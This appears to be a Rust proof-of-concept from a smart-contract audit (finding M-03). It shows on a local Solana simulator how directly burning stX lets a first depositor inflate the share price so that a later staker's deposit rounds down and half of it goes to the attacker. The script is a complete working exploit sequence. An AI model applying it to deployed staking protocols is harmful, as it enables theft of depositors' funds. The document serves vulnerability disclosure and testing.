//! M-03 (new): first-depositor inflation through a direct burn of stX.
//!
//! The stX price is `total_staked / stx_mint.supply`. Anyone can lower the supply
//! by burning their own stX through the token program, without calling stake_flow,
//! while `total_staked` stays the same. The attacker inflates the price of one stX,
//! and the victim's deposit is rounded down in `stake_liquid`.
//!
//! Needs a build where `stake_liquid` works (M-01 fixed):
//! `STAKE_FLOW_SO=<patched .so> cargo run --bin stx_burn_inflation`

use poc::{
    burn_stx_directly, expect_ok, fetch_config, initialize_protocol_config, mint_supply, program_so_path,
    setup, stake_liquid, stake_vault_pda, stx_mint_pda, token_balance, unstake_liquid,
    DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS, ONE_TOKEN,
};
use solana_sdk::signer::Signer;

fn main() {
    let mut env = setup();
    println!("program: {}", program_so_path());
    expect_ok(
        initialize_protocol_config(&mut env, DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS),
        "initialize",
    );

    let attacker_stake = 1_000 * ONE_TOKEN;
    let victim_stake = 1_999 * ONE_TOKEN;
    let (attacker, attacker_ata) = env.create_user(attacker_stake);
    let (victim, victim_ata) = env.create_user(victim_stake);

    // 1. Attacker is the first liquid staker and gets 1000 stX (1:1).
    expect_ok(stake_liquid(&mut env, &attacker, attacker_stake), "attacker stake_liquid");
    print_state(&env, "attacker stake_liquid 1000");

    // 2. Attacker burns all but 1 base unit of stX directly through the token program.
    let attacker_stx = token_balance(&env.svm, &env.stx_ata(&attacker.pubkey()));
    expect_ok(burn_stx_directly(&mut env, &attacker, attacker_stx - 1), "direct burn");
    print_state(&env, "attacker burns stX outside the program (supply = 1)");

    // 3. Victim stakes 1999 tokens: 1999e6 * 1 / 1000e6 = 1 base unit of stX.
    expect_ok(stake_liquid(&mut env, &victim, victim_stake), "victim stake_liquid");
    let victim_stx = token_balance(&env.svm, &env.stx_ata(&victim.pubkey()));
    print_state(&env, "victim stake_liquid 1999");
    println!("victim stX            : {victim_stx} base unit(s)");

    // 4. Attacker redeems its single base unit of stX for half of the pool.
    expect_ok(unstake_liquid(&mut env, &attacker, 1), "attacker unstake_liquid");
    print_state(&env, "attacker unstake_liquid 1 base unit");

    let attacker_out = token_balance(&env.svm, &attacker_ata);
    println!("attacker deposited    : {}", fmt(attacker_stake));
    println!("attacker withdrew     : {}", fmt(attacker_out));
    println!("attacker profit       : {}", fmt(attacker_out - attacker_stake));

    // 5. Victim redeems everything it has.
    expect_ok(unstake_liquid(&mut env, &victim, victim_stx), "victim unstake_liquid");
    let victim_out = token_balance(&env.svm, &victim_ata);
    println!("victim deposited      : {}", fmt(victim_stake));
    println!("victim withdrew       : {}", fmt(victim_out));
    println!("victim loss           : {}", fmt(victim_stake - victim_out));

    assert!(attacker_out > attacker_stake, "attacker profits");
    assert_eq!(attacker_out - attacker_stake, victim_stake - victim_out, "profit == victim loss");
}

fn print_state(env: &poc::Env, label: &str) {
    println!("--- {label}");
    println!("config.total_staked   : {}", fmt(fetch_config(&env.svm).total_staked));
    println!("stake_vault balance   : {}", fmt(token_balance(&env.svm, &stake_vault_pda())));
    println!("stX supply            : {} base units", mint_supply(&env.svm, &stx_mint_pda()));
}

fn fmt(amount: u64) -> String {
    format!("{}.{:06} ({amount})", amount / ONE_TOKEN, amount % ONE_TOKEN)
}
